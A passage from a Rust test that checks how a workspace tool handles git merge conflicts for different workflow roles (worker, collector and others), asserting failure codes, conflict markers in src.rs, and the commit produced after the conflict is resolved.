        a.workflow_role = Some(role.into());
        let result = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a,
            &[worker.clone(), later.clone()], &[]);
        let expected = format!("merge_conflict:{}:src.rs", &worker[..8]);
        if role == "worker" {
            assert_eq!(failure_code(&result.unwrap_err()), expected);
            continue;
        }
        let ws = result.unwrap();
        assert!(ws.conflict_prompt().unwrap().contains("src.rs"));
        let src = ws.path.join("src.rs");
        let text = std::fs::read_to_string(&src).unwrap();
        assert!(text.contains("<<<<<<<") && text.contains("worker") && text.contains("current"));
        assert!(ws.path.join("more.txt").exists());
        assert_eq!(workspace_head(&ws).unwrap(), base);
        if role == "collector" {
            assert_eq!(failure_code(&finalize_workspace(ws, "node").unwrap_err()), expected);
        } else {
            std::fs::write(&src, "current and worker\n").unwrap();
            let repo = ws.repo_dir.clone().unwrap();
            let sha = finalize_workspace(ws, "node").unwrap().unwrap();
            assert_eq!(git_out(&repo, &["rev-parse", &format!("{sha}^")]).unwrap(), base);
            assert_eq!(git_out(&repo, &["show", &format!("{sha}:more.txt")]).unwrap(), "later");
        }
    }
    std::fs::remove_dir_all(dir).ok();
}
